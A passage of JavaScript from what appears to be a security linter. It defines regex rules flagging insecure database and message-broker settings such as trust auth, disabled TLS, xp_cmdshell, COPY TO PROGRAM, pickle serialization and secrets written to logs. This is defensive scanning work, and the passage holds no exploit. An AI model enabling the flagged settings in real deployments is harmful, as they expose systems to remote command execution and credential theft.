      openDefault = i;
      break;
    }
  }
  if (openDefault < 0) return false;
  let closeDefault = Math.min(codeLines.length - 1, idx + 25);
  for (let i = idx; i <= closeDefault; i++) {
    if (/<\/default>/i.test(codeLines[i])) {
      closeDefault = i;
      break;
    }
  }
  for (let i = openDefault; i <= closeDefault; i++) {
    if (/<password_(?:sha256_hex|double_sha1_hex|bcrypt_hash)\b/i.test(codeLines[i])) {
      return false;
    }
  }
  return true;
}

const SENSITIVE_LOG_PROP_RE =
  /(?:->|\.)(?:(?:password|passwd|passwordHash|password_hash|secret|secretKey|secret_key|clientSecret|client_secret|apiSecret|api_secret|privateKey|private_key|accessToken|access_token|refreshToken|refresh_token|idToken|id_token|creditCard|credit_card|cardNumber|card_number|cvv|cvc|ssn)\b|(?:getPassword|getSecret|getPrivateKey|getAccessToken)\s*\(\s*\))/gi;

function isConsoleLogSensitiveField(codeLines, idx, match, fileCtx) {
  if (fileCtx && fileCtx.logUnclosedSafeLines.has(idx)) return false;
  const openParenIdx = match.index + match[0].indexOf('(');
  if (openParenIdx < 0) return false;
  const parts = [];
  let depth = 0;
  let quote = null;
  let escaped = false;
  const maxLook = Math.min(codeLines.length - 1, idx + 3);
  for (let look = idx; look <= maxLook; look++) {
    const ln = codeLines[look];
    const startCol = look === idx ? openParenIdx : 0;
    let segStart = -1;
    for (let i = startCol; i < ln.length; i++) {
      const ch = ln[i];
      if (quote !== null) {
        if (escaped) {
          escaped = false;
        } else if (ch === '\\' && quote !== '`') {
          escaped = true;
        } else if (ch === quote) {
          quote = null;
        }
        continue;
      }
      if (depth >= 2 && (ch === "'" || ch === '"' || ch === '`')) {
        quote = ch;
        continue;
      }
      if (ch === '(') {
        depth++;
        if (depth === 1) {
          segStart = i + 1;
          continue;
        }
      } else if (ch === ')') {
        depth--;
        if (depth === 0) {
          if (segStart >= 0 && i > segStart) parts.push(ln.slice(segStart, i));
          break;
        }
      }
      if (depth >= 1 && segStart < 0) segStart = i;
    }
    if (depth === 0) break;
    if (segStart >= 0 && segStart < ln.length) parts.push(ln.slice(segStart));
    parts.push('\n');
    quote = null;
    escaped = false;
  }
  const argsText = parts.join('');
  SENSITIVE_LOG_PROP_RE.lastIndex = 0;
  let propMatch;
  while ((propMatch = SENSITIVE_LOG_PROP_RE.exec(argsText)) !== null) {
    const before = argsText.slice(Math.max(0, propMatch.index - 128), propMatch.index);
    const propEnd = propMatch.index + propMatch[0].length;
    const after = argsText.slice(propEnd, propEnd + 64);
    const receiverPrefix = before.replace(/[A-Za-z0-9_$?.[\]]+$/, '');
    if (
      /\b(?:Boolean|bool|len|strlen|mask|redact|sanitize|hash|sha256|sha512|hmac|hmacSha256|isset|empty|Object\.keys|Objects\.(?:nonNull|isNull)|String\.(?:IsNullOrEmpty|IsNullOrWhiteSpace)|bcrypt\.[A-Za-z0-9_]+)\s*\(\s*$/i.test(
        receiverPrefix
      )
    ) {
      continue;
    }
    if (/(?:\btypeof\s+|\bnot\s+|!!|!\s*\(?)\s*$/.test(receiverPrefix)) {
      continue;
    }
    if (
      /^\s*(?:\?\.|->|\.)\s*(?:length|size|name|id|arn|version|type|keys|exists|isEmpty|isBlank|hasOwnProperty|last4|brand|expiresAt|expires_at|expMonth|expYear|path|region|fingerprint|prefix|status|createdAt|updatedAt|algorithm|provider|masked|keyId|key_id|label|ref)\b/i.test(
        after
      )
    ) {
      continue;
    }
    if (/^\s*(?:===?|!==?|!=|\?(?!\.)|\bis\s+(?:not\s+)?None\b)/.test(after)) {
      continue;
    }
    return true;
  }
  if (depth > 0 && fileCtx) {
    fileCtx.logUnclosedSafeLines.add(idx);
  }
  return false;
}

const RED_FLAG_RULES = [
  {
    id: 'pg_hba_trust_or_md5',
    rule: 'DAT-01',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (_ext, base) => PG_HBA_FILE_RE.test(base),
    regex: /^\s*(?:host(?:ssl|nossl|gssenc|nogssenc)?|local)\b/i,
    lineScopedCheck: true,
    customCheck: (codeLines, idx) => isPgHbaWeakAuthMethod(codeLines, idx),
    message: 'pg_hba.conf allows trust, plaintext password, or legacy md5 auth (require scram-sha-256 or peer/cert)',
  },
  {
    id: 'pg_hba_hostnossl',
    rule: 'DAT-02',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (_ext, base) => PG_HBA_FILE_RE.test(base),
    regex: /^\s*hostnossl\b/i,
    lineScopedCheck: true,
    customCheck: (codeLines, idx) => isPgHbaHostNoSslAllowed(codeLines, idx),
    message: 'pg_hba.conf explicitly permits unencrypted hostnossl TCP connections (use hostssl or reject)',
  },
  {
    id: 'pg_ssl_off',
    rule: 'DAT-02',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (_ext, base) => PG_CONF_FILE_RE.test(base),
    regex: /^\s*ssl(?:\s*=\s*|\s+)['"]?(?:off|false|no|0)['"]?(?:\s|$)/i,
    message: 'postgresql.conf disables TLS (ssl = off); enforce ssl = on with TLSv1.2+ / TLSv1.3',
  },
  {
    id: 'pg_security_definer_missing_search_path',
    rule: 'DAT-03',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext) => ext === '.sql',
    regex: /\bSECURITY\s+DEFINER\b/i,
    customCheck: (codeLines, idx, match, fileCtx) => isSecurityDefinerMissingSearchPath(codeLines, idx, match, fileCtx),
    message: 'SECURITY DEFINER routine does not pin a safe SET search_path (missing, DEFAULT, public, or pg_temp-first; pin SET search_path = "" or pg_catalog, app, pg_temp)',
  },
  {
    id: 'pg_grant_public_schema_create',
    rule: 'DAT-03',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext) => ext === '.sql',
    regex: /\bGRANT\s+(?:[^;\n]{0,128}\bCREATE\b\s+ON\s+SCHEMA\s+["']?public["']?|ALL(?:\s+PRIVILEGES)?(?:\s+ON\b|\s*$))/i,
    customCheck: (codeLines, idx, match, fileCtx) => isPgGrantToPublic(codeLines, idx, match, fileCtx),
    message: 'Grants CREATE on schema public or ALL PRIVILEGES to PUBLIC (enables object shadowing or unrestricted data access for every DB role)',
  },
  {
    id: 'pg_rls_tautological_write_policy',
    rule: 'DAT-04',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext) => ext === '.sql',
    regex: /\b(?:CREATE|ALTER)\s+POLICY\b/i,
    customCheck: (codeLines, idx, match, fileCtx) => isTautologicalWriteRlsPolicy(codeLines, idx, match, fileCtx),
    message: 'Write/ALL RLS policy uses tautological USING (true), USING (1 = 1), or WITH CHECK (true), bypassing tenant isolation',
  },
  {
    id: 'pg_disable_row_level_security',
    rule: 'DAT-04',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext) => ext === '.sql',
    regex: /\bDISABLE\s+ROW\s+LEVEL\s+SECURITY\b/i,
    customCheck: (codeLines, idx, match) => hasPrecedingSqlKeyword(codeLines, idx, match.index, /\bALTER\s+TABLE\b/i, 4),
    message: 'ALTER TABLE disables Row-Level Security (require ENABLE and FORCE ROW LEVEL SECURITY on multi-tenant tables)',
  },
  {
    id: 'pg_role_bypassrls_or_server_file_priv',
    rule: 'DAT-04',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext) => ext === '.sql',
    regex:
      /\b(?:CREATE|ALTER)\s+ROLE\b[^\n;]{0,256}\bBYPASSRLS\b|\bGRANT\s+(?:[^;\n]{0,128},\s*)?pg_(?:execute_server_program|read_server_files|write_server_files)\b/i,
    message: 'PostgreSQL role grants BYPASSRLS or server-side file/program predefined roles (pg_execute_server_program / pg_read_server_files / pg_write_server_files)',
  },
  {
    id: 'pg_session_level_tenant_set',
    rule: 'DAT-04',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext) => ext === '.sql' || APP_CODE_EXTS.has(ext),
    regex:
      /\bset_config\s*\(|\bSET\s+(?:SESSION\s+)?['"]?[a-z0-9_]+\.[a-z0-9_]*(?:tenant|org_id|account_id|workspace|user_id)[a-z0-9_]*['"]?\s*(?:=|\bTO\b)/i,
    customCheck: (codeLines, idx, match) => isSessionLevelTenantSet(codeLines, idx, match),
    message: 'Session-scoped tenant context (set_config(..., false) or SET [SESSION] ...) leaks across PgBouncer transaction pools (use set_config(..., true) or SET LOCAL)',
  },
  {
    id: 'pg_copy_program_exec',
    rule: 'DAT-09',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext) => ext === '.sql',
    regex: /\b(?:TO|FROM)\s+PROGRAM\b/i,
    customCheck: (codeLines, idx, match) => hasPrecedingSqlKeyword(codeLines, idx, match.index, /\bCOPY\b/i, 6),
    message: 'PostgreSQL COPY ... TO/FROM PROGRAM executes OS shell commands from SQL',
  },
  {
    id: 'pg_untrusted_language',
    rule: 'DAT-03',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext) => ext === '.sql',
    regex: /\bLANGUAGE\s+['"]?(?:plpython\d*u|plperlu|plsh|pltclu)['"]?\b/i,
    message: 'Untrusted PostgreSQL procedural language (plpythonu/plperlu/plsh/pltclu) grants unrestricted host OS access',
  },
  {
    id: 'pg_pgcrypto_hardcoded_key',
    rule: 'DAT-07',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext) => ext === '.sql' || APP_CODE_EXTS.has(ext),
    regex: /\bpgp_sym_(?:encrypt|decrypt)(?:_bytea)?\s*\(/i,
    customCheck: (codeLines, idx, match) => isHardcodedPgcryptoLiteral(codeLines, idx, match),
    message: 'Hardcoded string literal encryption key in pgp_sym_encrypt/decrypt (use KMS-wrapped keys via app AEAD or bound parameters)',
  },
  {
    id: 'mysql_local_infile_on',
    rule: 'DAT-09',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext, base) =>
      ext === '.cnf' ||
      ext === '.ini' ||
      ext === '.sql' ||
      ext === '.properties' ||
      YAML_EXTS.has(ext) ||
      APP_CODE_EXTS.has(ext) ||
      MYSQL_CONF_RE.test(base),
    regex:
      /(?:\b(?:loose[_-])?local[_-]infile\s*=\s*(?:(?:1|ON|true)\b|['"](?:1|ON|true)['"])|^\s*(?:loose[_-])?local[_-]infile\s*$|\ballowLoadLocalInfile\s*[:=]\s*(?:(?:true|1)\b|['"](?:true|1)['"]))/i,
    customCheck: (_codeLines, _idx, match, fileCtx) => {
      if (/^\s*(?:loose[_-])?local[_-]infile\s*$/i.test(match[0])) {
        return Boolean(fileCtx && (fileCtx.ext === '.cnf' || fileCtx.ext === '.ini' || MYSQL_CONF_RE.test(fileCtx.base)));
      }
      return true;
    },
    message: 'MySQL/MariaDB enables local_infile or JDBC allowLoadLocalInfile=true (allows arbitrary local file reads; set local_infile = OFF)',
  },
  {
    id: 'mysql_secure_file_priv_empty',
    rule: 'DAT-09',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext, base) => ext === '.cnf' || ext === '.ini' || MYSQL_CONF_RE.test(base),
    regex: /^\s*secure[_-]file[_-]priv\s*=\s*(?:""|''|\s*)$/i,
    message: 'MySQL secure_file_priv is empty, permitting unrestricted SELECT INTO OUTFILE / LOAD_FILE filesystem access',
  },
  {
    id: 'mysql_grant_all_wildcard_host',
    rule: 'DAT-01',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext) => ext === '.sql',
    regex:
      /\bGRANT\s+ALL(?:\s+PRIVILEGES)?\s+ON\s+\*\.\*\s+TO\s+(?:['"`][^'"`\n]+['"`]|[A-Za-z0-9_.-]+)\s*@\s*(?:['"`]%['"`]|%(?=[\s;]|$))/i,
    message: "MySQL grants ALL PRIVILEGES ON *.* to wildcard remote host '%' (scope privileges to app schema and VPC subnet)",
  },
  {
    id: 'mssql_xp_cmdshell_enabled',
    rule: 'DAT-09',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext) => ext === '.sql',
    regex:
      /\bsp_configure\s+(?:@configname\s*=\s*)?N?['"]xp_cmdshell['"]\s*,\s*(?:@configvalue\s*=\s*)?['"]?1['"]?(?:\s|;|,|$)/i,
    message: 'SQL Server enables xp_cmdshell (OS command execution from T-SQL; keep xp_cmdshell = 0)',
  },
  {
    id: 'redis_protected_mode_no',
    rule: 'DAT-05',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (_ext, base) => REDIS_CONF_RE.test(base),
    regex: /^\s*protected-mode\s+['"]?no['"]?(?:\s|$)/i,
    message: 'Redis/Valkey disables protected-mode (set protected-mode yes and bind to private interface with ACL auth)',
  },
  {
    id: 'redis_bind_all_interfaces',
    rule: 'DAT-05',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (_ext, base) => REDIS_CONF_RE.test(base),
    regex: /^\s*bind\s+(.+)$/i,
    lineScopedCheck: true,
    customCheck: (codeLines, idx, match) => isRedisBindAllInterfaces(codeLines, idx, match),
    message: 'Redis/Valkey binds to all network interfaces (0.0.0.0, ::, *, or ::*); restrict bind to loopback or private VPC address',
  },
  {
    id: 'redis_acl_default_nopass_all',
    rule: 'DAT-05',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext, base) => ext === '.acl' || REDIS_CONF_RE.test(base),
    regex: /^\s*user\s+(\S+)\s+(.+)$/i,
    lineScopedCheck: true,
    customCheck: (codeLines, idx, match) => isRedisAclUnauthAll(codeLines, idx, match),
    message: 'Redis/Valkey ACL user is enabled with nopass and +@all/allcommands (enables unauthenticated Lua EVAL/CONFIG RCE)',
  },
  {
    id: 'redis_tls_replication_or_cluster_disabled',
    rule: 'DAT-05',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (_ext, base) => REDIS_CONF_RE.test(base),
    regex: /^\s*tls-(?:replication|cluster)\s+['"]?no['"]?(?:\s|$)/i,
    message: 'Redis/Valkey disables TLS on replication or cluster bus links (enforce tls-replication yes and tls-cluster yes)',
  },
  {
    id: 'rabbitmq_guest_remote_access',
    rule: 'DAT-01',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (_ext, base) => RABBITMQ_CONF_RE.test(base),
    regex: /^\s*loopback_users\.guest\s*=\s*['"]?false['"]?(?:\s|$)|\{\s*loopback_users\s*,\s*\[\s*\]\s*\}/i,
    message: 'RabbitMQ enables remote access for the default guest/guest account (remove loopback_users.guest=false and delete default guest user)',
  },
  {
    id: 'kafka_allow_everyone_no_acl_or_plaintext_all',
    rule: 'DAT-02',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext, base) =>
      !isEnvTemplate(base) && (ext === '.properties' || ext === '.conf' || YAML_EXTS.has(ext) || isEnvFile(base)),
    regex:
      /(?:^\s*(?:-\s*)?['"]?(?:allow\.everyone\.if\.no\.acl\.found|KAFKA_(?:CFG_)?ALLOW_EVERYONE_IF_NO_ACL_FOUND)\s*[:=]\s*['"]?true['"]?\b|^\s*(?:-\s*)?['"]?(?:(?:advertised\.)?listeners|KAFKA_(?:CFG_)?(?:ADVERTISED_)?LISTENERS)\s*[:=][^\n#]{0,512}(?<=[:=\s,'"])PLAINTEXT:\/\/(?:(?:0\.0\.0\.0|\[::\]|::)(?::\d+)?|:\d+)(?=$|[\s,'";]))/i,
    message: 'Kafka broker allows unauthenticated fallback ACLs or binds a PLAINTEXT listener on all interfaces (enforce SASL_SSL and allow.everyone.if.no.acl.found=false)',
  },
  {
    id: 'mongo_auth_disabled',
    rule: 'DAT-06',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext, base) => MONGO_CONF_RE.test(base) || YAML_EXTS.has(ext),
    regex: /(?:^\s*(?:security\.)?authorization\s*:\s*['"]?disabled['"]?\s*$|^\s*security\s*:\s*\{[^\n}]*\bauthorization\s*:\s*['"]?disabled['"]?)/i,
    lineScopedCheck: true,
    customCheck: (codeLines, idx) => isMongoSecuritySetting(codeLines, idx),
    message: 'MongoDB security.authorization is disabled (enforce authorization: enabled with SCRAM-SHA-256 / x.509)',
  },
  {
    id: 'mongo_javascript_enabled',
    rule: 'DAT-06',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext, base) => MONGO_CONF_RE.test(base) || YAML_EXTS.has(ext),
    regex: /(?:^\s*(?:security\.)?javascriptEnabled\s*:\s*['"]?true['"]?\s*$|^\s*security\s*:\s*\{[^\n}]*\bjavascriptEnabled\s*:\s*['"]?true['"]?)/i,
    lineScopedCheck: true,
    customCheck: (codeLines, idx) => isMongoSecuritySetting(codeLines, idx),
    message: 'MongoDB enables server-side JavaScript ($where/$function); set security.javascriptEnabled: false',
  },
  {
    id: 'mongo_server_side_js_operator',
    rule: 'DAT-06',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext) => APP_CODE_EXTS.has(ext),
    regex: /(?:(?<![A-Za-z0-9_$])\$where\s*:(?!\s*(?:false|null|undefined)\b)|['"]\$where['"]\s*(?::|=>)|['"]\$function['"]\s*(?::|=>)\s*\{)/,
    message: 'MongoDB query uses server-side JavaScript operator ($where / $function); replace with native aggregation operators and disable javascriptEnabled',
  },
  {
    id: 'mongo_bind_all_interfaces',
    rule: 'DAT-06',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext, base) => MONGO_CONF_RE.test(base) || YAML_EXTS.has(ext),
    regex:
      /(?:^\s*(?:net\.)?(?:bindIp\s*:\s*([^\n#]+)|bindIpAll\s*:\s*['"]?true['"]?)\s*$|^\s*net\s*:\s*\{[^\n}]*(?:bindIp\s*:\s*([^\n},]+)|bindIpAll\s*:\s*['"]?true['"]?))/i,
    lineScopedCheck: true,
    customCheck: (codeLines, idx, match) =>
      isMongoBindAllInterfaces(codeLines, idx, [match[0], match[1] || match[2] || '']),
    message: 'MongoDB binds to all network interfaces (0.0.0.0, ::, or bindIpAll: true); restrict net.bindIp to loopback or private VPC address',
  },
  {
    id: 'mongo_tls_invalid_certs',
    rule: 'DAT-02',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (_ext, base) => !isEnvTemplate(base),
    regex:
      /(?:\b(?:tlsAllowInvalidCertificates|tlsInsecure|tlsAllowInvalidHostnames)['"]?\s*[:=]\s*['"]?true['"]?\b|\bsslValidate['"]?\s*[:=]\s*['"]?false['"]?\b|^\s*(?:net\.tls\.)?allowInvalidCertificates\s*:\s*['"]?true['"]?\s*$)/i,
    customCheck: (_codeLines, _idx, match, fileCtx) => {
      if (/\ballowInvalidCertificates\b/i.test(match[0])) {
        return Boolean(fileCtx && MONGO_CONF_RE.test(fileCtx.base));
      }
      return true;
    },
    message: 'Database/MongoDB TLS configuration disables certificate or hostname validation (allows MITM interception)',
  },
  {
    id: 'db_connection_tls_disabled',
    rule: 'DAT-02',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (_ext, base) => !isEnvTemplate(base),
    regex:
      /(?:\bsslmode\s*=\s*['"]?(?:disable|allow|prefer)['"]?\b|\bPGSSLMODE['"]?\s*[:=]\s*['"]?(?:disable|allow|prefer)['"]?\b|\bssl-mode\s*=\s*['"]?DISABLED['"]?\b|\bsslMode['"]?\s*[:=]\s*['"]?disabled['"]?\b|\buseSSL\s*=\s*['"]?false['"]?\b|\bserver_tls_sslmode\s*[:=]\s*['"]?(?:disable|allow|prefer)['"]?\b|\bEncrypt\s*=\s*(?:false|no|0)\b|\btls=skip-verify\b)/i,
    customCheck: (codeLines, idx, match) => isNonLocalDbTlsDisabled(codeLines, idx, match),
    message: 'Non-local database connection/pooler disables or downgrades TLS (require sslmode=verify-full or VERIFY_IDENTITY)',
  },
  {
    id: 'db_tls_unverified_cert_or_require',
    rule: 'DAT-02',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (_ext, base) => !isEnvTemplate(base),
    regex:
      /(?:\bsslmode\s*=\s*['"]?require['"]?\b|\bPGSSLMODE['"]?\s*[:=]\s*['"]?require['"]?\b|\bserver_tls_sslmode\s*[:=]\s*['"]?require['"]?\b|\bTrustServerCertificate['"]?\s*[:=]\s*['"]?(?:true|yes|1)['"]?\b)/i,
    customCheck: (codeLines, idx, match) => isNonLocalDbTlsDisabled(codeLines, idx, match),
    message: 'Database TLS uses sslmode=require or TrustServerCertificate=true without CA/hostname verification (upgrade to verify-full / TrustServerCertificate=false)',
  },
  {
    id: 'orm_prod_query_logging',
    rule: 'DAT-10',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext, base) => !isEnvTemplate(base) && ext !== '.sql',
    regex:
      /(?:\bcreate_(?:async_)?engine\s*\(|['"]?SQLALCHEMY_ECHO['"]?\s*\]?\s*=\s*True\b|\blog\s*:\s*\[|\b(?:hibernate\.show_sql|spring\.jpa\.show-sql)\s*[:=]\s*['"]?true['"]?\b|^\s*show-sql\s*:\s*['"]?true['"]?\s*$|<property\s+name=["']hibernate\.show_sql["'][^>]{0,128}>\s*true\s*<\/property>|\blogging\s*:\s*(?:true\b|['"]all['"]|\[[^\]\n]{0,256}['"]query['"]|\bconsole\.log\b)|\blogger\s*:\s*true\b)/i,
    customCheck: (codeLines, idx, match, fileCtx) => isOrmQueryLoggingContext(codeLines, idx, match, fileCtx),
    message: 'ORM/JPA full SQL query logging is enabled (leaks PII, tokens, and bind parameters to logs; disable in production)',
  },
  {
    id: 'elasticsearch_security_disabled',
    rule: 'DAT-06',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext, base) => !isEnvTemplate(base) && (SEARCH_CONF_RE.test(base) || YAML_EXTS.has(ext) || isEnvFile(base)),
    regex:
      /(?:^\s*(?:-\s*)?['"]?xpack\.security\.enabled\s*[:=]\s*['"]?false['"]?(?:['"]|\s|$)|^\s*(?:-\s*)?['"]?plugins\.security\.disabled\s*[:=]\s*['"]?true['"]?(?:['"]|\s|$)|^\s*(?:-\s*)?['"]?DISABLE_SECURITY_PLUGIN\s*[:=]\s*['"]?true['"]?(?:['"]|\s|$)|^\s*enabled\s*:\s*['"]?false['"]?\s*$)/i,
    lineScopedCheck: true,
    customCheck: (codeLines, idx, match, fileCtx) => {
      if (/^\s*enabled\s*:/i.test(match[0])) {
        return Boolean(
          fileCtx &&
            SEARCH_CONF_RE.test(fileCtx.base) &&
            isInsideNestedYamlParents(codeLines, idx, /^\s*security\s*:/i, /^\s*xpack\s*:/i, 30)
        );
      }
      return true;
    },
    message: 'Elasticsearch/OpenSearch security plugin is disabled (leaves cluster open to unauthenticated reads and writes)',
  },
  {
    id: 'clickhouse_empty_default_password',
    rule: 'DAT-06',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (_ext, base) => CLICKHOUSE_USERS_RE.test(base),
    regex: /<password(?:\s*\/>|>\s*<\/password>)/i,
    lineScopedCheck: true,
    customCheck: (codeLines, idx, match, fileCtx) => isClickhouseEmptyDefaultPassword(codeLines, idx, match, fileCtx),
    message: 'ClickHouse default user has an empty <password/> element without a hashed password (set <password_sha256_hex> and restrict <networks>)',
  },
  {
    id: 'celery_pickle_serializer',
    rule: 'DAT-07',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext, base) =>
      !isEnvTemplate(base) &&
      (ext === '.py' || ext === '.ini' || ext === '.toml' || YAML_EXTS.has(ext) || ext === '.json' || isEnvFile(base)),
    regex:
      /\b(?:accept_content|task_serializer|result_serializer|CELERY_ACCEPT_CONTENT|CELERY_TASK_SERIALIZER|CELERY_RESULT_SERIALIZER)['"]?/i,
    customCheck: (codeLines, idx, match, fileCtx) => isCeleryPickleConfig(codeLines, idx, match, fileCtx),
    message: 'Celery worker enables pickle serialization (allows arbitrary RCE via compromised Redis/RabbitMQ broker; restrict to json)',
  },
  {
    id: 'console_log_sensitive_field',
    rule: 'DAT-10',
    signal: 'HIGH_RISK_PATTERN',
    matchFile: (ext) => APP_CODE_EXTS.has(ext),
    regex:
      /(?:\b(?:console\.(?:log|info|warn|error|debug|trace)|Console\.Write(?:Line)?|(?:logger|log|logging)\.(?:log|info|warn|warning|error|debug|trace|fatal|critical|print|println|printf|Print|Println|Printf|Fatal|Fatalf|Panic|Panicf)|slog\.(?:Info|Warn|Error|Debug)|fmt\.(?:Print|Println|Printf)|error_log)\s*\(|(?:\$?(?:logger|log)->|Log::)(?:log|info|warn|warning|error|debug|notice|critical|alert|emergency)\s*\()/,
    customCheck: (codeLines, idx, match, fileCtx) => isConsoleLogSensitiveField(codeLines, idx, match, fileCtx),
    message: 'Application log call outputs a sensitive credential, token, or PII field (redact or omit secrets/PII from logs)',
  },
];

for (const rf of RED_FLAG_RULES) {
  const matchFlags = rf.regex.flags.includes('g') ? rf.regex.flags : `${rf.regex.flags}g`;
  rf._globalRegex = new RegExp(rf.regex.source, matchFlags);
}

function maskXmlComments(rawLines) {
  let inXmlComment = false;
  return rawLines.map((lineText) => {
    if (lineText.length > MAX_LINE_LENGTH) {
      if (inXmlComment) {
        const end = lineText.indexOf('-->');
        if (end >= 0) {
          inXmlComment = false;
          return lineText.slice(end + 3);
        }
        return '';
      }
      return lineText;
    }
    if (!inXmlComment && !lineText.includes('<!--')) return lineText;
    let out = '';
    let idx = 0;
    while (idx < lineText.length) {
      if (inXmlComment) {
        const end = lineText.indexOf('-->', idx);
        if (end < 0) break;
        inXmlComment = false;
        out += ' ';
        idx = end + 3;
      } else {
        const start = lineText.indexOf('<!--', idx);
        if (start < 0) {
          out += lineText.slice(idx);
          break;
        }
        out += lineText.slice(idx, start);
        inXmlComment = true;
        idx = start + 4;
      }
    }
    return out;
  });
}

function readSqlDollarTag(src, idx) {
  if (src[idx] !== '$') return null;
  if (src[idx + 1] === '$') return '$$';
  if (!/[A-Za-z_]/.test(src[idx + 1] || '')) return null;
  const maxEnd = Math.min(src.length, idx + 64);
  for (let j = idx + 2; j < maxEnd; j++) {
    const c = src[j];
    if (c === '$') return src.slice(idx, j + 1);
    if (!/[A-Za-z0-9_]/.test(c)) return null;
  }
  return null;
}

function maskPythonMultilineStrings(rawLines) {
  let delim = null;
  let maskCurrent = false;
  return rawLines.map((lineText) => {
    if (lineText.length > MAX_LINE_LENGTH) {
      if (delim && lineText.includes(delim)) {
        delim = null;
        maskCurrent = false;
      }
      return lineText;
    }
    if (!delim && !lineText.includes('"""') && !lineText.includes("'''")) return lineText;
    const out = [];
    let quote = null;
    let esc = false;
    for (let i = 0; i < lineText.length; i++) {
      const ch = lineText[i];
      if (delim) {
        if (esc) {
          esc = false;
          if (!maskCurrent) out.push(ch);
          continue;
        }
        if (ch === '\\') {
          esc = true;
          if (!maskCurrent) out.push(ch);
          continue;
        }
        if (lineText.slice(i, i + 3) === delim) {
          if (maskCurrent) out.push(' ');
          else out.push(delim);
          delim = null;
          maskCurrent = false;
          i += 2;
          continue;
        }
        if (!maskCurrent) out.push(ch);
        continue;
      }
      if (quote) {
        out.push(ch);
        if (esc) esc = false;
        else if (ch === '\\') esc = true;
        else if (ch === quote) quote = null;
        continue;
      }
      if (ch === '#') {
        out.push(lineText.slice(i));
        break;
      }
      if (lineText.slice(i, i + 3) === '"""' || lineText.slice(i, i + 3) === "'''") {
        delim = lineText.slice(i, i + 3);
        const prefix = out.join('');
        maskCurrent = /^\s*(?:[rRuUbBfF]{0,2})$/.test(prefix);
        if (maskCurrent) {
          out.length = 0;
          out.push(' ');
        } else {
          out.push(delim);
        }
        i += 2;
        continue;
      }
      if (ch === '"' || ch === "'") {
        quote = ch;
      }
      out.push(ch);
    }
    return out.join('');
  });
}

function maskMultilineBlockComments(rawLines, ext = '.js') {
  let blockDepth = 0;
  let inBacktick = false;
  let inCsVerbatim = false;
  let sqlDollarTag = null;
  let inSqlSingleQuote = false;
  let sqlEscapeMode = false;
  const supportsBacktick = BACKTICK_MULTILINE_EXTS.has(ext);
  const goRawBacktick = ext === '.go';
  const isSql = ext === '.sql';
  const supportsJsRegex =
    ext === '.ts' || ext === '.tsx' || ext === '.js' || ext === '.jsx' || ext === '.mjs' || ext === '.cjs' || ext === '.mts' || ext === '.cts';
  const isMarkupJsx = ext === '.jsx' || ext === '.tsx' || ext === '.vue' || ext === '.svelte' || ext === '.astro';
  return rawLines.map((lineText) => {
    if (lineText.length > MAX_LINE_LENGTH) {
      if (blockDepth > 0) {
        const end = lineText.indexOf('*/');
        if (end >= 0) {
          blockDepth = 0;
          return lineText.slice(end + 2);
        }
        return '';
      }
      if (inBacktick && lineText.includes('`')) inBacktick = false;
      if (inCsVerbatim && lineText.includes('"')) inCsVerbatim = false;
      if (sqlDollarTag && lineText.includes(sqlDollarTag)) sqlDollarTag = null;
      if (inSqlSingleQuote && lineText.includes("'")) {
        inSqlSingleQuote = false;
        sqlEscapeMode = false;
      }
      return lineText;
    }
    if (
      blockDepth === 0 &&
      !inBacktick &&
      !inCsVerbatim &&
      !sqlDollarTag &&
      !inSqlSingleQuote &&
      !lineText.includes('/*') &&
      !(supportsBacktick && lineText.includes('`')) &&
      !(ext === '.cs' && lineText.includes('@"')) &&
      !(isSql && (lineText.includes('$') || lineText.includes("'")))
    ) {
      return lineText;
    }
    const out = [];
    let quote = null;
    let verbatim = false;
    let escaped = false;
    let prevTokenType = 'op';
    const regexBudget = { remaining: lineText.length };
    for (let i = 0; i < lineText.length; i++) {
      const ch = lineText[i];
      if (blockDepth > 0) {
        if (isSql && ch === '/' && lineText[i + 1] === '*') {
          blockDepth++;
          i++;
          continue;
        }
        if (ch === '*' && lineText[i + 1] === '/') {
          blockDepth--;
          if (blockDepth === 0) out.push(' ');
          i++;
        }
        continue;
      }
      if (sqlDollarTag !== null) {
        if (ch === '$' && lineText.startsWith(sqlDollarTag, i)) {
          out.push(sqlDollarTag);
          i += sqlDollarTag.length - 1;
          sqlDollarTag = null;
          continue;
        }
        out.push(ch);
        continue;
      }
      if (inSqlSingleQuote) {
        out.push(ch);
        if (sqlEscapeMode && escaped) {
          escaped = false;
        } else if (sqlEscapeMode && ch === '\\') {
          escaped = true;
        } else if (ch === "'" && lineText[i + 1] === "'") {
          out.push("'");
          i++;
        } else if (ch === "'") {
          inSqlSingleQuote = false;
          sqlEscapeMode = false;
        }
        continue;
      }
      if (inCsVerbatim) {
        out.push(ch);
        if (ch === '"' && lineText[i + 1] === '"') {
          out.push('"');
